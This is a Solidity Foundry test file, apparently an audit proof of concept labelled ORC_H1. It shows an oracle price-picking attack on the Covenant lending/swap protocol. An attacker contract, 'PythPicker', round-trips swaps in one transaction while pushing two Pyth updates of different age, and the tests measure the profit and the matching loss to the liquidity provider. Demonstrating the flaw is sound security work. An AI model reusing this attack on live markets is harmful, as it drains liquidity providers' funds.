// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity ^0.8.30;

import "forge-std/Test.sol";
import {PythStructs} from "@pyth/PythStructs.sol";
import {CovenantCurator} from "../../src/curators/CovenantCurator.sol";
import {PythOracle} from "../../src/curators/oracles/pyth/PythOracle.sol";
import {Covenant, MarketId, MarketParams} from "../../src/Covenant.sol";
import {LatentSwapLEX} from "../../src/lex/latentswap/LatentSwapLEX.sol";
import {FixedPoint} from "../../src/lex/latentswap/libraries/FixedPoint.sol";
import {AssetType, SwapParams, MintParams, RedeemParams, SynthTokens} from "../../src/interfaces/ICovenant.sol";
import {MockERC20} from "../mocks/MockERC20.sol";
import {LatentSwapLib} from "../../src/periphery/libraries/LatentSwapLib.sol";
import {IERC20} from "@openzeppelin/token/ERC20/IERC20.sol";

/// Pyth-like mock: like real Pyth, stores any (validly signed) update whose publishTime is newer than the stored one.
contract RealisticPythH1 {
    PythStructs.Price internal _p;
    function getPriceUnsafe(bytes32) external view returns (PythStructs.Price memory) { return _p; }
    function getUpdateFee(bytes[] calldata) external pure returns (uint256) { return 0; }
    function updatePriceFeeds(bytes[] calldata data) external payable {
        for (uint256 i; i < data.length; i++) {
            (int64 price, uint256 t) = abi.decode(data[i], (int64, uint256));
            if (t > _p.publishTime) _p = PythStructs.Price({price: price, conf: 0, expo: -8, publishTime: t});
        }
    }
}

/// Attacker contract: both legs execute inside ONE transaction (one external call).
contract PythPicker {
    Covenant immutable covenant; IERC20 immutable base;
    constructor(Covenant c, IERC20 b) { covenant = c; base = b; base.approve(address(c), type(uint256).max); }

    function run(MarketId id, MarketParams calldata mp, uint256 amt, bytes calldata upd1, bytes calldata upd2)
        external returns (uint256 zOut, uint256 baseOut)
    {
        // leg 1: base -> zToken, pushing observation #1
        zOut = covenant.swap(SwapParams({marketId: id, marketParams: mp, assetIn: AssetType.BASE,
            assetOut: AssetType.DEBT, to: address(this), amountSpecified: amt, amountLimit: 0, isExactIn: true,
            data: upd1, msgValue: 0}));
        // leg 2: zToken -> base, pushing observation #2
        baseOut = covenant.swap(SwapParams({marketId: id, marketParams: mp, assetIn: AssetType.DEBT,
            assetOut: AssetType.BASE, to: address(this), amountSpecified: zOut, amountLimit: 0, isExactIn: true,
            data: upd2, msgValue: 0}));
    }
}

contract ORC_H1_Test is Test {
    uint160 internal constant P_MAX = uint160((1095445 * FixedPoint.Q96) / 1000000);
    uint160 internal constant P_MIN = uint160(FixedPoint.Q192 / P_MAX);
    uint256 internal constant MAX_STALENESS = 5 minutes; // realistic, well inside the adapter's 15-minute cap
    uint256 internal constant AMT = 10e18;

    Covenant covenant; LatentSwapLEX lex; CovenantCurator curator; RealisticPythH1 pyth; PythOracle oracle;
    address base; address quote; MarketId id; MarketParams mp; IERC20 aT; IERC20 zT;
    address lp = address(0x1111);
    PythPicker attacker;

    function upd(int64 price, uint256 t) internal pure returns (bytes memory) {
        bytes[] memory d = new bytes[](1);
        d[0] = abi.encode(price, t);
        return abi.encode(d);
    }

    function setUp() public {
        vm.warp(1_000_000);
        base = address(new MockERC20(address(this), "B", "B", 18));
        quote = address(new MockERC20(address(this), "Q", "Q", 18));
        covenant = new Covenant(address(this));
        lex = new LatentSwapLEX(address(this), address(covenant), P_MAX, P_MIN,
            LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9500),
            LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9999),
            5012540000000000, 30 days, 0); // swapFee 0 as in script/CreateLEXParams.json
        covenant.setEnabledLEX(address(lex), true);
        pyth = new RealisticPythH1();
        oracle = new PythOracle(address(pyth), base, quote, bytes32(uint256(1)), MAX_STALENESS, 250);
        curator = new CovenantCurator(address(this));
        curator.govSetConfig(base, quote, address(oracle));
        covenant.setEnabledCurator(address(curator), true);
        pyth.updatePriceFeeds(abi.decode(upd(2000e8, block.timestamp - 60), (bytes[])));
        mp = MarketParams({baseToken: base, quoteToken: quote, curator: address(curator), lex: address(lex)});
        id = covenant.createMarket(mp, hex"");
        SynthTokens memory st = lex.getSynthTokens(id);
        aT = IERC20(st.aToken); zT = IERC20(st.zToken);

        // honest LP provides the liquidity (holds all aTokens + zTokens)
        MockERC20(base).mint(lp, 1000e18);
        vm.startPrank(lp);
        IERC20(base).approve(address(covenant), type(uint256).max);
        covenant.mint(MintParams({marketId: id, marketParams: mp, baseAmountIn: 1000e18, to: lp,
            minATokenAmountOut: 0, minZTokenAmountOut: 0, data: hex"", msgValue: 0}));
        vm.stopPrank();
        vm.warp(block.timestamp + 1 days);
        covenant.updateState(id, mp, upd(2000e8, block.timestamp - 60), 0);
        vm.warp(block.timestamp + 1 days);
        covenant.updateState(id, mp, upd(2000e8, block.timestamp - 280), 0); // stored price 280 s old

        attacker = new PythPicker(covenant, IERC20(base));
        MockERC20(base).mint(address(attacker), AMT);
    }

    /// Runs the two-leg trade, then lets the LP exit everything at the (common) final price 1980.
    /// attack=true : leg1 pushes 2020 @ t-240, leg2 pushes the newer 1980 @ t-30 (all inside maxStaleness).
    /// attack=false: same two trades, but the price is fixed at 1980 for both legs (leg2's update is not newer, ignored).
    function _scenario(bool attack) internal returns (uint256 attackerOut, uint256 lpOut, uint256 supplyDrop) {
        uint256 T = block.timestamp;
        bytes memory u1 = attack ? upd(2020e8, T - 240) : upd(1980e8, T - 30);
        bytes memory u2 = upd(1980e8, T - 30);
        uint256 supply0 = covenant.getMarketState(id).baseSupply;

        (, attackerOut) = attacker.run(id, mp, AMT, u1, u2); // single transaction
        supplyDrop = supply0 + AMT - covenant.getMarketState(id).baseSupply - attackerOut;
        assertEq(supplyDrop, 0, "baseSupply accounting: all base out went to attacker");
        assertEq(zT.balanceOf(address(attacker)), 0, "attacker fully round-tripped");
        assertEq(aT.balanceOf(address(attacker)), 0);

        // honest LP exits (same block, same oracle price 1980 in both scenarios)
        uint256 a = aT.balanceOf(lp); uint256 z = zT.balanceOf(lp);
        assertEq(a, aT.totalSupply(), "LP holds all aTokens");
        assertEq(z, zT.totalSupply(), "LP holds all zTokens");
        uint256 before = IERC20(base).balanceOf(lp);
        vm.prank(lp);
        covenant.redeem(RedeemParams({marketId: id, marketParams: mp, aTokenAmountIn: a / 10, zTokenAmountIn: z / 10,
            to: lp, minAmountOut: 0, data: hex"", msgValue: 0}));
        lpOut = IERC20(base).balanceOf(lp) - before; // value of 10% of the LP position (redeem cap limits one call)
    }

    function test_ORC_H1_attackerGainIsLPLoss() public {
        uint256 snap = vm.snapshot();
        (uint256 ctrlOut, uint256 ctrlLp,) = _scenario(false);
        vm.revertTo(snap);
        (uint256 atkOut, uint256 atkLp,) = _scenario(true);

        emit log_named_decimal_uint("attacker base in           ", AMT, 18);
        emit log_named_decimal_uint("control: attacker base out ", ctrlOut, 18);
        emit log_named_decimal_uint("attack : attacker base out ", atkOut, 18);
        emit log_named_decimal_uint("control: LP redeem (10%)   ", ctrlLp, 18);
        emit log_named_decimal_uint("attack : LP redeem (10%)   ", atkLp, 18);

        // Control: price fixed between legs -> no profit
        assertLe(ctrlOut, AMT, "control: no profit at a single price");
        // Attack: risk-free profit in one tx (~ 2020/1980 - 1 = 2.02%)
        uint256 profit = atkOut - AMT;
        assertGt(profit, AMT / 100, "attack: > 1% atomic profit");

        // Victim: whatever the attacker gained (vs control) is missing from the LP's position.
        // Since the LP owns 100% of the remaining synths, total LP value = market baseSupply; measured on a 10% slice.
        uint256 attackerGainVsCtrl = atkOut - ctrlOut;
        uint256 lpLossHalf = ctrlLp - atkLp;
        emit log_named_decimal_uint("attacker gain vs control   ", attackerGainVsCtrl, 18);
        emit log_named_decimal_uint("LP loss vs control (x10)    ", lpLossHalf * 10, 18);
        assertGt(lpLossHalf, 0, "LP loses");
        assertApproxEqAbs(lpLossHalf * 10, attackerGainVsCtrl, 100, "LP loss == attacker gain");
    }

    /// Market-level conservation: the attacker's gain leaves the pool that backs the LP's synths.
    function test_ORC_H1_poolDrained() public {
        uint256 supply0 = covenant.getMarketState(id).baseSupply;
        uint256 T = block.timestamp;
        (, uint256 out) = attacker.run(id, mp, AMT, upd(2020e8, T - 240), upd(1980e8, T - 30));
        uint256 supply1 = covenant.getMarketState(id).baseSupply;
        assertGt(out, AMT);
        assertEq(supply0 - supply1, out - AMT, "pool backing LP shrinks by exactly the attacker profit");
        assertEq(IERC20(base).balanceOf(address(covenant)), supply1 + covenant.getMarketState(id).protocolFeeGrowth);
    }
}
